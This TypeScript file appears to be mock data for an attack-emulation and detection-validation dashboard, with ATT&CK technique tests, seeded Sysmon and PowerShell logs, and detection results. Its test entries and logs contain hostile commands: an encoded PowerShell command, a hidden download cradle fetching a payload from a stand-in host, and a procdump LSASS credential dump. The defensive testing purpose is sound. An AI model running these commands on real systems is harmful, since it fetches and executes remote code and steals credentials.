import { AttackCategory, DetectionResult, LogRecord, RunTestResponse } from "@/lib/types";

export const attackCategories: AttackCategory[] = [
  {
    id: "execution",
    name: "Execution",
    techniques: [
      {
        id: "T1059.001",
        name: "PowerShell",
        atomicTests: [
          {
            id: "atomics-ps-1",
            name: "Suspicious Encoded Command",
            description: "Runs a Base64-encoded PowerShell payload to emulate command obfuscation.",
            command: "powershell.exe -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
            executor: "powershell",
            telemetry: ["Windows Event ID 4104", "Sysmon Event ID 1", "EDR Process Tree"]
          },
          {
            id: "atomics-ps-2",
            name: "Download Cradle Simulation",
            description: "Simulates PowerShell retrieval of a remote payload without actual malware.",
            command: "powershell.exe -NoProfile -WindowStyle Hidden -Command \"IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')\"",
            executor: "powershell",
            telemetry: ["Proxy Logs", "PowerShell Script Block", "DNS Query Logs"]
          }
        ]
      },
      {
        id: "T1059.003",
        name: "Windows Command Shell",
        atomicTests: [
          {
            id: "atomics-cmd-1",
            name: "Recon via cmd.exe",
            description: "Uses native command shell to enumerate users and local groups.",
            command: "cmd.exe /c whoami && net user && net localgroup administrators",
            executor: "command_prompt",
            telemetry: ["Sysmon Event ID 1", "4688 Process Creation"]
          }
        ]
      }
    ]
  },
  {
    id: "credential-access",
    name: "Credential Access",
    techniques: [
      {
        id: "T1003.001",
        name: "LSASS Memory",
        atomicTests: [
          {
            id: "atomics-lsass-1",
            name: "Procdump LSASS Emulation",
            description: "Emulates LSASS dump behavior for detection engineering validation.",
            command: "procdump.exe -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp",
            executor: "command_prompt",
            telemetry: ["Sysmon Event ID 10", "EDR Credential Dump Alert", "File Creation Events"]
          }
        ]
      }
    ]
  },
  {
    id: "discovery",
    name: "Discovery",
    techniques: [
      {
        id: "T1087.001",
        name: "Local Account Discovery",
        atomicTests: [
          {
            id: "atomics-discovery-1",
            name: "Enumerate Users",
            description: "Queries local accounts as a low-noise discovery action.",
            command: "Get-LocalUser | Select-Object Name, Enabled, LastLogon",
            executor: "powershell",
            telemetry: ["PowerShell 4103", "Local Security Logs"]
          }
        ]
      }
    ]
  }
];

export const seededLogs: LogRecord[] = [
  {
    id: "evt-001",
    timestamp: "2026-04-24T14:03:21.113Z",
    message: {
      actor: { user: { name: "DEMO\\analyst", uid: null, type: null, email_addr: null } },
      subject: { user: { name: null, uid: null } },
      target: { user: { name: null, uid: null } },
      src_endpoint: { ip: null, port: null, country: null },
      dst_endpoint: { ip: null, port: null },
      client: { ip: null },
      process: {
        name: "powershell.exe",
        parent: { name: "explorer.exe" },
        command_line: "powershell.exe -EncodedCommand SQBFAFg..."
      },
      application: { name: "Sysmon" },
      http_request: { user_agent: null },
      status: null,
      status_code: null,
      status_detail: "powershell.exe launched with an encoded command and hidden window style.",
      status_id: "1",
      outcome: { result: null },
      authentication: { requirement: null, result: null },
      mfa: { result: null },
      device: { uid: "DEMO-HOST-01" },
      cloud: { provider: null, region: null, account: { uid: null }, project_uid: null },
      resource: { name: null, type: null },
      service: { name: null },
      category_uid: null,
      category_name: "process",
      class_uid: null,
      class_name: "Sysmon",
      type_uid: null,
      type_name: "process_start",
      activity_id: "1",
      activity_name: "Process Create",
      severity: "High",
      severity_id: null,
      observables: [
        { name: "process.name", value: "powershell.exe", type: "process" },
        { name: "process.command_line", value: "powershell.exe -EncodedCommand SQBFAFg...", type: "command_line" }
      ],
      raw_data: {
        Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        CommandLine: "powershell.exe -EncodedCommand SQBFAFg...",
        ParentImage: "C:\\Windows\\explorer.exe",
        User: "DEMO\\analyst"
      }
    }
  },
  {
    id: "evt-002",
    timestamp: "2026-04-24T14:03:21.944Z",
    message: {
      actor: { user: { name: "DEMO\\analyst", uid: null, type: null, email_addr: null } },
      subject: { user: { name: null, uid: null } },
      target: { user: { name: null, uid: null } },
      src_endpoint: { ip: null, port: null, country: null },
      dst_endpoint: { ip: null, port: null },
      client: { ip: null },
      process: {
        name: "powershell.exe",
        parent: { name: null },
        command_line: "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')"
      },
      application: { name: "PowerShell" },
      http_request: { user_agent: null },
      status: null,
      status_code: null,
      status_detail: "Script block logging captured IEX and DownloadString execution pattern.",
      status_id: "4104",
      outcome: { result: null },
      authentication: { requirement: null, result: null },
      mfa: { result: null },
      device: { uid: "DEMO-HOST-01" },
      cloud: { provider: null, region: null, account: { uid: null }, project_uid: null },
      resource: { name: null, type: null },
      service: { name: null },
      category_uid: null,
      category_name: "process",
      class_uid: null,
      class_name: "PowerShell",
      type_uid: null,
      type_name: "script_block",
      activity_id: "4104",
      activity_name: "Script Block Logging",
      severity: "High",
      severity_id: null,
      observables: [
        { name: "process.name", value: "powershell.exe", type: "process" },
        {
          name: "process.command_line",
          value: "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')",
          type: "command_line"
        }
      ],
      raw_data: {
        ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')",
        HostApplication: "powershell.exe",
        UserId: "DEMO\\analyst"
      }
    }
  },
  {
    id: "evt-003",
    timestamp: "2026-04-24T14:03:26.217Z",
    message: {
      actor: { user: { name: null, uid: null, type: null, email_addr: null } },
      subject: { user: { name: null, uid: null } },
      target: { user: { name: null, uid: null } },
      src_endpoint: { ip: null, port: null, country: null },
      dst_endpoint: { ip: null, port: null },
      client: { ip: null },
      process: {
        name: "powershell.exe",
        parent: { name: "explorer.exe" },
        command_line: null
      },
      application: { name: "Sigma Correlation" },
      http_request: { user_agent: null },
      status: null,
      status_code: null,
      status_detail: "Detection rule matched encoded PowerShell execution with suspicious child process lineage.",
      status_id: "DET-PS-001",
      outcome: { result: "matched" },
      authentication: { requirement: null, result: null },
      mfa: { result: null },
      device: { uid: "DEMO-HOST-01" },
      cloud: { provider: null, region: null, account: { uid: null }, project_uid: null },
      resource: { name: null, type: null },
      service: { name: null },
      category_uid: null,
      category_name: "detection",
      class_uid: null,
      class_name: "Sigma",
      type_uid: null,
      type_name: "correlation",
      activity_id: "DET-PS-001",
      activity_name: "Detection Match",
      severity: "Medium",
      severity_id: null,
      observables: [{ name: "process.name", value: "powershell.exe", type: "process" }],
      raw_data: {
        RuleName: "Suspicious PowerShell EncodedCommand",
        Confidence: 0.94,
        MitreTechnique: "T1059.001"
      }
    }
  }
];

export const seededDetectionResults: DetectionResult[] = [
  {
    rule: "Suspicious PowerShell EncodedCommand",
    status: "Detected",
    confidence: 94,
    summary: "Script block and process creation telemetry aligned with the expected encoded execution pattern."
  },
  {
    rule: "Download Cradle via PowerShell WebClient",
    status: "Investigating",
    confidence: 72,
    summary: "Network telemetry and script block coverage are present, but parent lineage enrichment is incomplete."
  },
  {
    rule: "Credential Dump Tool Invocation",
    status: "Missed",
    confidence: 31,
    summary: "No analytic currently correlates procdump access to lsass.exe in this sample environment."
  }
];

export function buildRunResponse(testId: string): RunTestResponse {
  const selected =
    attackCategories
      .flatMap((category) => category.techniques)
      .flatMap((technique) => technique.atomicTests)
      .find((test) => test.id === testId) ?? attackCategories[0].techniques[0].atomicTests[0];

  return {
    executionId: `exec-${selected.id}-${Date.now()}`,
    status: "completed",
    output: [
      `[init] Loading atomic test ${selected.id} (${selected.name})`,
      `[executor] ${selected.executor}`,
      `[command] ${selected.command}`,
      "[precheck] Host reachability OK",
      "[attack] Simulation started",
      "[attack] Generated process creation, script block, and endpoint telemetry",
      "[post] Built a related Elastic KQL detection query from the attack profile and collected logs",
      "[post] Collected detection summary and normalized log bundle",
      "[result] Atomic test completed successfully"
    ],
    detectionResults: seededDetectionResults
  };
}
